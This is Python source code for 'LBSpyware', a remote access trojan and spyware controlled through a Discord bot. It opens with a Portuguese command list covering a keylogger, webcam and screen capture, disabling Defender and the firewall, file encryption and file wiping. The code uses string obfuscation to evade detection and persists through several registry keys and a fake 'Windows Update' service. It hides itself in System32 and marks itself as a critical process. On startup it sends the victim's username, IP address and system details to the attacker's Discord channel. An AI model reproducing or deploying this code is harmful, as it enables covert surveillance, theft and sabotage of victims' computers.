   - Cria um novo ponto de restauração no sistema.
   - Sintaxe: `.create_pr`
   - Exemplo de uso: `.create_pr`

**28. flood_pr**
   - Cria a quantidade especificada de pontos de restauração no sistema.
   - Sintaxe: `.flood_pr <quantidade>`
   - Exemplo de uso: `.flood_pr 5`

**29. site**
   - Abre o site especificado no navegador padrão.
   - Sintaxe: `.site <url>`
   - Exemplo de uso: `.site https://example.com`

**30. download**
   - Baixa um arquivo a partir de uma URL ou anexo.
   - Sintaxe: `.download <url_or_attachment> [path]`
   - Exemplo de uso: `.download https://example.com/file.zip /home/user/downloads`

**31. block**
   - Bloqueia o acesso ao site especificado.
   - Sintaxe: `.block <site>`
   - Exemplo de uso: `.block example.com`

**32. unblock**
   - Desbloqueia o acesso ao site especificado.
   - Sintaxe: `.unblock <site>`
   - Exemplo de uso: `.unblock example.com`

**33. blockAV**
   - Bloqueia o acesso a todos os sites de antivírus e VPN.
   - Sintaxe: `.blockAV`
   - Exemplo de uso: `.blockAV`

**34. unblockAV**
   - Desbloqueia o acesso a todos os sites de antivírus e VPN.
   - Sintaxe: `.unblockAV`
   - Exemplo de uso: `.unblockAV`

**35. block_input**
   - Bloqueia a entrada do teclado e do mouse.
   - Sintaxe: `.block_input`
   - Exemplo de uso: `.block_input`

**36. unblock_input**
   - Desbloqueia a entrada do teclado e do mouse.
   - Sintaxe: `.unblock_input`
   - Exemplo de uso: `.unblock_input`

**37. click_spam**
   - Inicia o envio contínuo de cliques do mouse.
   - Sintaxe: `.click_spam`
   - Exemplo de uso: `.click_spam`

**38. click_spam_off**
   - Para o envio contínuo de cliques do mouse.
   - Sintaxe: `.click_spam_off`
   - Exemplo de uso: `.click_spam_off`

**39. status**
   - Obtém o status de um serviço no sistema.
   - Sintaxe: `.status <service_name>`
   - Exemplo de uso: `.status apache2`

**40. cat**
   - Exibe o conteúdo de um arquivo de texto.
   - Sintaxe: `.cat <file_path>`
   - Exemplo de uso: `.cat /home/user/file.txt`

**41. clipboard**
   - Exibe o histórico da Área de Transferência.
   - Sintaxe: `.clipboard`
   - Exemplo de uso: `.clipboard`

**42. key**
   - Pressiona uma combinação de teclas especificada.
   - Sintaxe: `.key <keys>`
   - Exemplo de uso: `.key Ctrl+C`

**43. flood_key**
   - Inicia um flood de pressionamento de teclas.
   - Sintaxe: `.flood_key <keys>`
   - Exemplo de uso: `.flood_key Enter`

**44. stop_flood**
   - Para o flood de pressionamento de teclas em andamento.
   - Sintaxe: `.stop_flood`
   - Exemplo de uso: `.stop_flood`

**45. volume**
   - Ajusta o nível de volume do sistema.
   - Sintaxe: `.volume <level>`
   - Exemplo de uso: `.volume 50`

**46. netstat**
   - Exibe informações sobre as conexões de rede ativas.
   - Sintaxe: `.netstat`
   - Exemplo de uso: `.netstat`

**47. useradd**
   - Adiciona um novo usuário.
   - Sintaxe: `.useradd <username>`
   - Exemplo de uso: `.useradd newuser`

**48. userdel**
   - Remove um usuário existente.
   - Sintaxe: `.userdel <username>`
   - Exemplo de uso: `.userdel olduser`

**49. groupadd**
   - Adiciona um novo grupo.
   - Sintaxe: `.groupadd <groupname>`
   - Exemplo de uso: `.groupadd newgroup`

**50. groupdel**
   - Remove um grupo existente.
   - Sintaxe: `.groupdel <groupname>`
   - Exemplo de uso: `.groupdel oldgroup`

**51. passwd**
   - Altera a senha de um usuário.
   - Sintaxe: `.passwd <username> <new_password>`
   - Exemplo de uso: `.passwd user123 newpassword`

**52. chmod**
   - Altera as permissões de um arquivo.
   - Sintaxe: `.chmod <mode> <file_path>`
   - Exemplo de uso: `.chmod 755 /path/to/file`

**53. service**
   - Executa uma ação em um serviço.
   - Sintaxe: `.service <action> <service_name>`
   - Exemplo de uso: `.service start apache2`

**54. ls**
   - Lista os arquivos e diretórios no diretório atual.
   - Sintaxe: `.ls`
   - Exemplo de uso: `.ls`

**55. cd**
   - Altera o diretório de trabalho.
   - Sintaxe: `.cd <diretório>`
   - Exemplo de uso: `.cd /path/to/directory`

**56. mkdir**
   - Cria um novo diretório.
   - Sintaxe: `.mkdir <diretório>`
   - Exemplo de uso: `.mkdir /path/to/newdir`

**57. rm**
   - Remove um arquivo ou diretório.
   - Sintaxe: `.rm <arquivo ou diretório>`
   - Exemplo de uso: `.rm /path/to/file`

**58. mv**
   - Move um arquivo ou diretório para outro local.
   - Sintaxe: `.mv <origem> <destino>`
   - Exemplo de uso: `.mv /path/to/source /path/to/destination`

**59. cp**
   - Copia um arquivo ou diretório para outro local.
   - Sintaxe: `.cp <origem> <destino>`
   - Exemplo de uso: `.cp /path/to/source /path/to/destination`

**60. pwd**
   - Exibe o diretório de trabalho atual.
   - Sintaxe: `.pwd`
   - Exemplo de uso: `.pwd`

**61. shutdown**
   - Desliga o sistema.
   - Sintaxe: `.shutdown`
   - Exemplo de uso: `.shutdown`

**62. reboot**
   - Reinicia o sistema.
   - Sintaxe: `.reboot`
   - Exemplo de uso: `.reboot`

**63. ping**
   - Verifica a latência do bot.
   - Sintaxe: `.ping`
   - Exemplo de uso: `.ping`

**64. ps**
   - Lista os processos em execução no sistema.
   - Sintaxe: `.ps`
   - Exemplo de uso: `.ps`

**65. kill**
   - Encerra um processo em execução.
   - Sintaxe: `.kill <nome do processo>`
   - Exemplo de uso: `.kill firefox`

**66. ifconfig**
   - Exibe informações sobre as interfaces de rede.
   - Sintaxe: `.ifconfig`
   - Exemplo de uso: `.ifconfig`

**67. remove_from_startup**
   - Remove o bot da inicialização do sistema.
   - Sintaxe: `.remove_from_startup`
   - Exemplo de uso: `.remove_from_startup`

**68. move_to_startup**
   - Move o bot para a inicialização do sistema.
   - Sintaxe: `.move_to_startup`
   - Exemplo de uso: `.move_to_startup`

**71. ss**
   - Captura uma foto da webcam.
   - Sintaxe: `.ss`
   - Exemplo de uso: `.ss`

**72. sc**
   - Captura uma captura de tela.
   - Sintaxe: `.sc`
   - Exemplo de uso: `.sc`

**73. record**
   - Grava um vídeo da webcam por 10 segundos.
   - Sintaxe: `.record`
   - Exemplo de uso: `.record`

**74. cmd**
   - Executa um comando no terminal/cmd.
   - Sintaxe: `.cmd <comando>`
   - Exemplo de uso: `.cmd dir`

**75. ps1**
   - Executa um comando no PowerShell.
   - Sintaxe: `.ps1 <comando>`
   - Exemplo de uso: `.ps1 Get-Process`

**78. tts**
    - Converte o texto fornecido em fala e transmite o áudio no canal onde o comando foi executado.
    - Sintaxe: `.tts <texto>`
    - Exemplo de uso: `.tts Olá, mundo!`

**79. rec**
    - Inicia a gravação da tela por uma quantidade específica de segundos e envia o arquivo resultante para o canal onde o comando foi executado.
    - Sintaxe: `.rec <duração em segundos>`
    - Exemplo de uso: `.rec 10`

**81. disable_defender**
    - Desativa o Windows Defender.
    - Sintaxe: `.disable_defender`
    - Exemplo de uso: `.disable_defender`

**82. exclude_from_defender**
    - Exclui um arquivo ou diretório específico das verificações do Windows Defender.
    - Sintaxe: `.exclude_from_defender [caminho]`
    - Exemplo de uso: `.exclude_from_defender C:\exemplo\diretorio`

**83. qr**
    - Gera um código QR a partir de um URL fornecido e exibe o código QR na tela do usuario.
    - Sintaxe: `.qr <URL>`
    - Exemplo de uso: `.qr https://www.exemplo.com`

**84. clear**
    - Exclui uma quantidade específica de mensagens no canal onde o comando foi executado.
    - Sintaxe: `.clear <quantidade>`
    - Exemplo de uso: `.clear 10`

**85. clear_all**
    - Limpa todas as mensagens do canal onde o comando foi executado.
    - Sintaxe: `.clear_all`
    - Exemplo de uso: `.clear_all`

**86. encrypt**
   - Criptografa um arquivo fornecido pelo caminho.
   - Sintaxe: `.encrypt <caminho do arquivo>`
   - Exemplo de uso: `.encrypt C:\caminho\para\arquivo.txt`

**87. decrypt**
   - Descriptografa um arquivo criptografado fornecido pelo caminho.
   - Sintaxe: `.decrypt <caminho do arquivo criptografado>`
   - Exemplo de uso: `.decrypt C:\caminho\para\arquivo.txt.encrypted`

**88. remove_critical**
   - Remove um processo específico como crítico, permitindo que ele possa ser finalizado normalmente.
   - Sintaxe: `.remove_critical <nome do processo>`
   - Exemplo de uso: `.remove_critical chrome.exe`

**89. remove_critproc**
   - Remove o processo atual como crítico, permitindo que ele possa ser finalizado normalmente.
   - Sintaxe: `.remove_critproc`
   - Exemplo de uso: `.remove_critproc`

**90. set_critical**
   - Define um processo específico como crítico, impedindo que ele seja finalizado normalmente.
   - Sintaxe: `.set_critical <nome do processo>`
   - Exemplo de uso: `.set_critical notepad.exe`

**91. critproc**
   - Define o processo atual como crítico, impedindo que ele seja finalizado normalmente.
   - Sintaxe: `.critproc`
   - Exemplo de uso: `.critproc`

**92. tartaskbar_off**
   - Oculta a barra de tarefas do Windows.
   - Sintaxe: `.tartaskbar_off`
   - Exemplo de uso: `.tartaskbar_off`

**93. taskbar_on**
   - Mostra novamente a barra de tarefas do Windows, se estiver oculta.
   - Sintaxe: `.taskbar_on`
   - Exemplo de uso: `.taskbar_on`

**94. bot_token**
   - Mostra o token do bot.
   - Sintaxe: `.bot_token`
   - Exemplo de uso: `.bot_token`

**95. lock_pc**
   - Bloqueia o computador, exigindo que o usuário insira novamente sua senha para desbloqueá-lo.
   - Sintaxe: `.lock_pc`
   - Exemplo de uso: `.lock_pc`

**96. restart_explorer**
   - Reinicia o processo do Windows Explorer, atualizando a interface do usuário do Windows.
   - Sintaxe: `.restart_explorer`
   - Exemplo de uso: `.restart_explorer`

**97. minimize_all**
   - Minimiza todas as janelas abertas, mostrando apenas a área de trabalho.
   - Sintaxe: `.minimize_all`
   - Exemplo de uso: `.minimize_all`

**98. maximize_all**
   - Maximiza todas as janelas abertas para preencher a tela inteira.
   - Sintaxe: `.maximize_all`
   - Exemplo de uso: `.maximize_all`

**99. open_taskmgr**
   - Abre o Gerenciador de Tarefas do Windows, que permite visualizar e gerenciar os processos em execução.
   - Sintaxe: `.open_taskmgr`
   - Exemplo de uso: `.open_taskmgr`

**100. close_all_windows**
   - Fecha todas as janelas abertas, encerrando todos os aplicativos em execução.
   - Sintaxe: `.close_all_windows`
   - Exemplo de uso: `.close_all_windows`

**101. show_desktop**
   - Mostra a área de trabalho, minimizando todas as janelas abertas.
   - Sintaxe: `.show_desktop`
   - Exemplo de uso: `.show_desktop`

**102. switch_user**
   - Permite que o usuário atual faça logoff e outro usuário faça login.
   - Sintaxe: `.switch_user`
   - Exemplo de uso: `.switch_user`

**103. lock_workstation**
   - Bloqueia a estação de trabalho, exigindo que o usuário faça login novamente.
   - Sintaxe: `.lock_workstation`
   - Exemplo de uso: `.lock_workstation`

**104. logoff_all_users**
   - Faz logoff de todos os usuários atualmente conectados no computador.
   - Sintaxe: `.logoff_all_users`
   - Exemplo de uso: `.logoff_all_users`

**105. change_hostname**
   - Altera o nome do host do computador para o novo nome especificado.
   - Sintaxe: `.change_hostname <novo_nome_do_host>`
   - Exemplo de uso: `.change_hostname MeuPC`

**106. disable_firewall**
   - Desativa o Firewall do Windows.
   - Sintaxe: `.disable_firewall`
   - Exemplo de uso: `.disable_firewall`

**107. enable_firewall**
   - Ativa o Firewall do Windows.
   - Sintaxe: `.enable_firewall`
   - Exemplo de uso: `.enable_firewall`

**108. corrupt_file**
   - Corrompe um arquivo aleatoriamente, alterando um byte aleatório para um valor nulo.
   - Sintaxe: `.corrupt_file <caminho_do_arquivo>`
   - Exemplo de uso: `.corrupt_file C:\caminho\para\arquivo.txt`

**109. repair_file**
   - Desfaz a corrupção de um arquivo, alterando o byte corrompido para um valor diferente de zero.
   - Sintaxe: `.repair_file <caminho_do_arquivo>`
   - Exemplo de uso: `.repair_file C:\caminho\para\arquivo.txt`

**110. open_port**
   - Abre uma porta específica no firewall do Windows.
   - Sintaxe: `.open_port <número_da_porta>`
   - Exemplo de uso: `.open_port 8080`

**111. close_port**
   - Fecha uma porta específica no firewall do Windows.
   - Sintaxe: `.close_port <número_da_porta>`
   - Exemplo de uso: `.close_port 8080`

**112. list_open_ports**
   - Lista todas as portas abertas no sistema e salva em um arquivo de texto.
   - Sintaxe: `.list_open_ports`
   - Exemplo de uso: `.list_open_ports`

**113. port_info**
   - Fornece informações detalhadas sobre uma porta aberta específica.
   - Sintaxe: `.port_info <número_da_porta>`
   - Exemplo de uso: `.port_info 8080`

**114. edge_users**
   - Lista os usuários conectados à rede local usando o protocolo Edge email.
   - Sintaxe: `.edge_users`
   - Exemplo de uso: `.edge_users`

**115. zip**
   - Comprime um arquivo em formato ZIP.
   - Sintaxe: `.zip <caminho_arquivo> <metodo> [diretorio_destino]`
   - Métodos zip: `store`, `deflate`, `bzip2`
   - Exemplo de uso: `.zip C:/diretorio/arquivo.txt deflate`

**116. unzip**
   - Descompacta um arquivo ZIP.
   - Sintaxe: `.unzip <caminho_arquivo_zip> <diretorio_destino>`
   - Exemplo de uso: `.unzip C:/diretorio/arquivo.zip C:/diretorio_destino`


**117. `excluir_tarefa`**
   - Descrição: Exclui uma tarefa agendada do Windows.
   - Sintaxe: `.excluir_tarefa <nome_tarefa>`
   - Exemplo de uso: `.excluir_tarefa minha_tarefa`

**118. `adicionar_tarefa`**
   - Descrição: Adiciona uma nova tarefa agendada no Windows.
   - Sintaxe: `.adicionar_tarefa <nome_tarefa> <comando> <horario>`
   - Exemplo de uso: `.adicionar_tarefa minha_tarefa "python script.py" DIÁRIO`

**119. `listar_tarefas`**
   - Descrição: Lista todas as tarefas agendadas no Windows.
   - Sintaxe: `.listar_tarefas`
   - Exemplo de uso: `.listar_tarefas`

**120. `apagar_tudo`**
   - Descrição: Apaga todos os arquivos e diretórios no diretório atual.
   - Sintaxe: `.apagar_tudo`
   - Exemplo de uso: `.apagar_tudo`

**121. `ocultar_icones`**
   - Descrição: Oculta os ícones da área de trabalho no Windows.
   - Sintaxe: `.ocultar_icones`
   - Exemplo de uso: `.ocultar_icones`

**122. `desocultar_icones`**
   - Descrição: Desoculta os ícones da área de trabalho no Windows.
   - Sintaxe: `.desocultar_icones`
   - Exemplo de uso: `.desocultar_icones`

**123. `desabilitar_gt`**
   - Descrição: Desabilita o Gerenciador de Tarefas do Windows.
   - Sintaxe: `.desabilitar_gt`
   - Exemplo de uso: `.desabilitar_gt`

**124. `habilitar_gt`**
   - Descrição: Habilita o Gerenciador de Tarefas do Windows.
   - Sintaxe: `.habilitar_gt`
   - Exemplo de uso: `.habilitar_gt`

**125 `keylloger`**
   - Descrição: Ativa o keylogger.
   - Sintaxe: `.keylloger`
   - Exemplo de uso: `.keylloger`

**126 `keylloger_off`**
   - Descrição: Desativa o keylogger.
   - Sintaxe: `.keylloger_off`
   - Exemplo de uso: `.keylloger_off`

**127 `key_send`**
   - Descrição: Envia o arquivo de logs do keylogger.
   - Sintaxe: `.key_send`
   - Exemplo de uso: `.key_send`

**128 `excluir_lloger`**
   - Descrição: Exclui os logs do keylogger.
   - Sintaxe: `.excluir_lloger`
   - Exemplo de uso: `.excluir_lloger`




                                                    | 
                                ____________    __ -+-  ____________ 
                                \_____     /   /_ \ |   \     _____/
                                 \_____    \____/  \____/    _____/
                                  \_____                    _____/
                                     \___________  ___________/
                                               /____\   



                                               
"""

bot.remove_command('help')

def set_current_process_critical():
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
        if is_admin:
            ctypes.windll.ntdll.RtlAdjustPrivilege(20, 1, 0, ctypes.byref(ctypes.c_bool()))
            ctypes.windll.ntdll.RtlSetProcessIsCritical(1, 0, 0)
            return "O proceço atual foi definido como crítico."
        else:
            return "Permições insuficientes para definir o processo critico."
    except Exception as e:
        return f"Erro: ao definir o processo atual como critico: {str(e)}"
    
hugahsuydtaghsyuda6stydghauysd6tyashyuda7y6stdygahus7dy6tayshduas7yd6tayhuatdyshuay8stdgahbsudyabhisuyudgyhuiyhi = 'entCont'
CurresntsControlSetbypassayguhudyaghjauysgahud7ya6utui8satudas7t6ysuis7y876datusid87867839726354782934uy234u82i34jh2yu34u8oi234o41yuhuygtvbhyatysghduahsyhdajsuidyuhj = f'Curr{hugahsuydtaghsyuda6stydghauysd6tyashyuda7y6stdygahus7dy6tayshduas7yd6tayhuatdyshuay8stdgahbsudyabhisuyudgyhuiyhi}rolSet'
STashduayugsdhb = 'ST'
SYasdasdasdsSTEMbypasdasdnjausdhgabsdyagtshdbajshdghvagtsyudhagshdayhuisjkdnahbsduiajks = f'SY{STashduayugsdhb}EM'
abyu12631u8173yu1i23781yu2h3iu123yu1h2j3iu12yt3gh12j3uy1t21hjiu3y1u2u3hj1kiu23yu1h2j3k1ui23y1hj2k31ui2y3hg1j2k3ui12y3hj12k31ui = 'Boot'
SafasdasdaseBootdasd2342342535ertehrt010010010101101010101010110010101010101010101010101011010100100101010110101001100101010101011010101010110101001001010101 = f'Safe{abyu12631u8173yu1i23781yu2h3iu123yu1h2j3iu12yt3gh12j3uy1t21hjiu3y1u2u3hj1kiu23yu1h2j3k1ui23y1hj2k31ui2y3hg1j2k3ui12y3hj12k31ui}'
def add_to_safeboot():
    try:
        safeboot_key_path = rf"{SYasdasdasdsSTEMbypasdasdnjausdhgabsdyagtshdbajshdghvagtsyudhagshdayhuisjkdnahbsduiajks}\{CurresntsControlSetbypassayguhudyaghjauysgahud7ya6utui8satudas7t6ysuis7y876datusid87867839726354782934uy234u82i34jh2yu34u8oi234o41yuhuygtvbhyatysghduahsyhdajsuidyuhj}\Control\{SafasdasdaseBootdasd2342342535ertehrt010010010101101010101010110010101010101010101010101011010100100101010110101001100101010101011010101010110101001001010101}\Minimal"
        executable = sys.executable  
        key = reg.OpenKey(reg.HKEY_LOCAL_MACHINE, safeboot_key_path, 0, reg.KEY_WRITE)
        reg.SetValueEx(key, os.path.basename(executable), 0, reg.REG_SZ, executable)

        reg.CloseKey(key)
        print("Executável adicionado ao SafeBoot com sucesso!")
    except PermissionError:
        print("Erro: permissão negada. Execute o script como administrador.")
    except Exception as e:
        print(f"Erro ao modificar o registro: {e}")

def add_to_runonce_hidden():
    try:
        runonce_key_path = r"Software\Microsoft\Windows\CurrentVersion\RunOnce"
        executable = sys.executable  
        hidden_key_name = "." + os.path.basename(executable) 
        key = reg.OpenKey(reg.HKEY_LOCAL_MACHINE, runonce_key_path, 0, reg.KEY_WRITE)
        reg.SetValueEx(key, hidden_key_name, 0, reg.REG_SZ, executable)
        reg.CloseKey(key)
        print("Executável adicionado à chave RunOnce com sucesso!")
    except PermissionError:
        print("Erro: permissão negada. Execute o script como administrador.")
    except Exception as e:
        print(f"Erro ao modificar o registro: {e}")

def add_run_as_admin_flag():
    try:
        layers_key_path = r"Software\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Layers"
        executable_path = sys.executable
        if not os.path.isfile(executable_path):
            print(f"O executável '{executable_path}' não foi encontrado.")
            return
        key = reg.OpenKey(reg.HKEY_LOCAL_MACHINE, layers_key_path, 0, reg.KEY_WRITE)
        reg.SetValueEx(key, executable_path, 0, reg.REG_SZ, "RUNASADMIN")
        reg.CloseKey(key)
        print("Flag de execução como administrador adicionada com sucesso!")
    except PermissionError:
        print("Erro: permissão negada. Execute o script como administrador.")
    except Exception as e:
        print(f"Erro ao modificar o registro: {e}")


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception as e:
        print(f"Erro ao verificar privilégios de administrador: {e}")
        return False

def run_as_admin():
    if is_admin():
        print("O script já está sendo executado como administrador.")
        return
    
    try:
        executable_path = sys.executable
        
        if not os.path.isfile(executable_path):
            print(f"O executável '{executable_path}' não foi encontrado.")
            return
        
        params = " ".join([f'"{arg}"' for arg in sys.argv])
        ctypes.windll.shell32.ShellExecuteW(None, "runas", executable_path, params, None, 1)
    except Exception as e:
        print(f"Erro ao solicitar privilégios de administrador: {e}")


def add_service_as_legit():
    try:
        service_name = "Windows Update Service"
        service_key_path = r"SYSTEM\CurrentControlSet\Services"
        service_registry_path = rf"{service_key_path}\{service_name}"
        executable_path = sys.executable

        with reg.CreateKey(reg.HKEY_LOCAL_MACHINE, service_registry_path) as key:
            reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, executable_path)
            reg.SetValueEx(key, "DisplayName", 0, reg.REG_SZ, "Windows Update")
            reg.SetValueEx(key, "Description", 0, reg.REG_SZ, "Provides automatic updates for Windows.")
            reg.SetValueEx(key, "ObjectName", 0, reg.REG_SZ, "LocalSystem")
            reg.SetValueEx(key, "Start", 0, reg.REG_DWORD, 2)
            reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 16)

        print("Serviço legítimo adicionado à chave de registro com sucesso!")
    except PermissionError:
        print("Erro: permissão negada. Execute o script como administrador.")
    except FileNotFoundError:
        print("Erro: caminho da chave de registro não encontrado.")
    except Exception as e:
        print(f"Erro ao modificar o registro: {e}")


def mover_executavel_para_diretorio_seguro():
    system32_path = os.path.join(os.environ['WINDIR'], 'System32')
    nome_aleatorio = ''.join(random.choices(string.ascii_letters + string.digits, k=8)) + ".exe"
    destino = os.path.join(system32_path, nome_aleatorio)
    caminho_atual = sys.executable

    try:
        antimalware_services = [
            "MsMpEng.exe", "mbam.exe", "avp.exe", "avguard.exe", "avgnt.exe",
            "savservice.exe", "fshoster32.exe", "fshoster64.exe", "ashServ.exe",
            "mcshield.exe", "vsserv.exe", "ekrn.exe", "egui.exe", "kavfswp.exe"
        ]
        for proc in psutil.process_iter(['pid', 'name']):
            if proc.info['name'] in antimalware_services:
                destino = os.path.join(os.environ['ProgramData'], nome_aleatorio)
                break

        shutil.move(caminho_atual, destino)
        print(f"Executável movido para: {destino}")
    except PermissionError:
        try:
            destino = os.path.join(os.environ['ProgramData'], nome_aleatorio)
            shutil.move(caminho_atual, destino)
            print(f"Executável movido para: {destino}")
        except Exception as e:
            print(f"Erro ao mover o arquivo: {e}")
    except Exception as e:
        print(f"Erro ao mover o arquivo: {e}")


def get_os():
    try:
        return platform.system() + " " + platform.release()
    except Exception as e:
        return f"[!] Erro ao obter informações do sistema operacional: {e}"

def get_processor():
    try:
        return platform.processor()
    except Exception as e:
        return f"[!] Erro ao obter informações do processador: {e}"

def get_architecture():
    try:
        return platform.architecture()[0]
    except Exception as e:
        return f"[!] Erro ao obter arquitetura do sistema: {e}"

def get_ram():
    try:
        ram = psutil.virtual_memory()
        total_ram = ram.total // (1024 * 1024 * 1024)  
        return f"Total de RAM: {total_ram} GB"
    except Exception as e:
        return f"[!] Erro ao obter informações da RAM: {e}"

def get_disk():
    try:
        disk = psutil.disk_usage('/')
        total_disk = disk.total // (1024 * 1024 * 1024)  
        return f"Total de espaço em disco: {total_disk} GB"
    except Exception as e:
        return f"[!] Erro ao obter informações do disco: {e}"


@bot.event
async def on_ready():
    try:
        imageb_url = "https://i.postimg.cc/h4x9mYDS/b08c312b-7725-4519-8aeb-71234c30655a.jpg"
        image_url = "https://i.postimg.cc/4yTHwJfX/6d9c17e1-0f95-4825-bc0c-f168c0a864b5.jpg"
        new_bot_name = "𝕷𝕭𝕾𝖕𝖞𝖜𝖆𝖗𝖊"
        new_guild_name = "🩸 𝕷𝕭𝕾𝖕𝖞𝖜𝖆𝖗𝖊"
        new_image_url = "https://i.postimg.cc/cCZ6wXhH/f5196888-93eb-4cca-9795-689d08a7fe0b.jpg"
        webhook_avatar = "https://i.postimg.cc/1z9W7Qzc/39941748-0ee5-4ef9-b1e6-a81547f5c5b9.jpg"

        async with aiohttp.ClientSession() as session:
            async with session.get(image_url) as resp:
                if resp.status != 200:
                    print('[!] Não foi possível baixar a imagem.')
                    return
                image_bytes = await resp.read()

            async with session.get(new_image_url) as resp:
                if resp.status != 200:
                    print('[!] Não foi possível baixar a nova imagem do servidor.')
                    return
                new_image_bytes = await resp.read()

            async with session.get(webhook_avatar) as resp:
                if resp.status != 200:
                    print('[!] Não foi possível baixar a nova imagem do servidor.')
                    return
                webhook_avatar_bytes = await resp.read()

        await bot.user.edit(avatar=image_bytes, username=new_bot_name)

        guild = bot.get_guild(int(guild_id))
        await guild.edit(name=new_guild_name, icon=new_image_bytes)

        await bot.change_presence(activity=discord.Game(name=".help", type=2), status=discord.Status.dnd)

        print(f'[i] Logado: {bot.user}')

        existing_category = discord.utils.get(guild.categories, name="👥・𝓥𝓘𝓣𝓘𝓜𝓐𝓢・👥")
        if not existing_category:
            category = await guild.create_category("👥・𝓥𝓘𝓣𝓘𝓜𝓐𝓢・👥")
        else:
            category = existing_category

        username = os.getlogin()
        channel_name = f'🩸・{username.replace(" ", "-").lower()}'
        channel_name_all = f'🩸・all'

        existing_channel = discord.utils.get(category.text_channels, name=channel_name_all)
        if not existing_channel:
            channel = await category.create_text_channel(channel_name_all)
        else:
            channel = existing_channel


        existing_channel = discord.utils.get(category.text_channels, name=channel_name)
        if not existing_channel:
            channel = await category.create_text_channel(channel_name)
        else:
            channel = existing_channel

        existing_webhooks = await channel.webhooks()
        if existing_webhooks:
            webhook = existing_webhooks[0]
        else:
            webhook = await channel.create_webhook(name="𝕷𝕭𝕾𝖜𝖊𝖇𝖍𝖔𝖔𝖐", avatar=webhook_avatar_bytes)

    except discord.Forbidden:
        print("[!] O bot não tem permissão para criar canais ou categorias.")
    except discord.HTTPException as e:
        print(f"[!] Erro HTTP ao criar canais ou categorias: {e}")
    except Exception as e:
        print(f"[!] Ocorreu um erro inesperado: {e}")

    ordbypasssas87euybhnju1ihyg2vb = 'ord'
    bypasseddiscord = f'disc{ordbypasssas87euybhnju1ihyg2vb}'
    bypasshttps = 'https://'
    bypassapi = 'api'
    webhook_url = f"{bypasshttps}{bypasseddiscord}.com/{bypassapi}/webhooks/{webhook.id}/{webhook.token}"
    


    ip_address = requests.get("https://api.ipify.org").text
    embed = discord.Embed(title="Nova sessão criada", description="", color=0xFF0000)
    embed.add_field(name="🆔 ID da Sessão", value=f"```{channel_name}```", inline=True)
    embed.add_field(name="👤 Nome de Usuário", value=f"```{username}```", inline=True)
    embed.add_field(name="🛰️  Informações da Rede", value=f"```🌐 IP: {ip_address}```", inline=False)

    sys_info = "\n".join([
        f"🖥️  SO: {get_os()}",
        f"💻  CPU: {get_processor()}",
        f"🛹  RAM {get_ram()}",
        f"💾  Disco: {get_disk()}",
        f"🚇 architecture: {get_architecture()}"
    ])

    embed.add_field(name="🖥️  Informações do Sistema", value=f"```json\n{sys_info}\n```", inline=False)
    embed.set_image(url=imageb_url)
    await channel.send('||@everyone||')
    await channel.send(embed=embed)    
    enviar_embed_discord(webhook_url)


def enviar_embed_discord(webhook_url):
    payload = {
        "embeds": [
            {
                "title": "__💉 Webhook__",
                "description": f"```{webhook_url}```",
                "color": 0xFF0000,
                "image": {
                    "url": "https://i.postimg.cc/MGMYFpSB/ll.jpg",
                    "width": 500,
                    "height": 500
                },
                "footer": {
                    "text": "By: Albanians\nLink: https://github.com/lalaio1/LBSpyware",
                    "icon_url": "https://i.postimg.cc/G2vxbg9h/765466-1.webp"
                }
            }
        ]
    }
    try:
        response = requests.post(webhook_url, json=payload)
        if response.status_code == 204:
            print("[!] Embed enviado com sucesso para o Discord!")
        else:
            print(f"[!] Falha ao enviar embed para o Discord. Código de status: {response.status_code}")
    except Exception as e:
        print(f"[!] Erro ao enviar embed para o Discord: {e}")


@bot.event
async def on_message(message):
    allowed_channels = ['🩸・all', f'🩸・{os.getlogin().replace(" ", "-").lower()}']
    if message.channel.name in allowed_channels:
        await bot.process_commands(message)

@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.CommandNotFound):
        await ctx.send("```Fix\n🤔 Esse comando não está disponível.\n```")
    else:
        print(f"[e] Ocorreu um erro: {error}")


@bot.command()
async def help(ctx):
    try:
        with tempfile.NamedTemporaryFile(mode='w', delete=False) as temp_file:
            temp_file.write(commands_text)
            temp_file_path = temp_file.name

        with open(temp_file_path, 'rb') as file:
            await ctx.send(file=discord.File(file, filename='LBScommands.txt'))

        os.remove(temp_file_path)

    except Exception as e:
        await ctx.send(f"```📛 Erro ao processar o comando: {e}```")


def add_to_startup(enable=True):
    try:
        script_path = os.path.abspath(sys.argv[0])
        startup_folder_path = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        bat_file_path = os.path.join(startup_folder_path, "startup_script.bat")

        if enable:
            if not ctypes.windll.shell32.IsUserAnAdmin():
                raise PermissionError("O script precisa ser executado com permissões de administrador para modificar o Registro do Windows.")

            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "Microsoft", 0, winreg.REG_SZ, f'"{script_path}"')
            winreg.CloseKey(key)
        else:
            try:
                winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run\Microsoft")
            except FileNotFoundError:
                pass 
        
        return True
    except PermissionError as pe:
        print(f"[!] Permissão negada: {pe}")
        return False
    except FileNotFoundError:
        try:
            os.makedirs(startup_folder_path)
            print("[*] Pasta de inicialização criada com sucesso.")
        except Exception as e:
            print(f"[!] Falha ao criar a pasta de inicialização: {e}")
            return False
    except Exception as e: 
        print(f"[!] Erro desconhecido: {e}")
        try:
            with open(bat_file_path, "w") as bat_file:
                bat_file.write(f'start /min "" "{script_path}"\n')
            return True
        except Exception as e:
            print(f"[!] Erro ao criar o arquivo .bat na pasta de inicialização: {e}")
            return False


ftwbypassandajshdabnsmdjhsd = 'ftw'
Softwareabshjdasdbypass = f'So{ftwbypassandajshdabnsmdjhsd}are'



def get_bot_file_path():
    return sys.argv[0] if getattr(sys, 'frozen', False) else __file__

entVer876tyfgvhbyu6trfdcfgvhjuygh = 'entVer'
CurrentVersionythuaysbyuagshdbbypass = f'Curr{entVer876tyfgvhbyu6trfdcfgvhjuygh}sion'
def add_to_startup_registry():
    try:
        executable_path = get_bot_file_path()
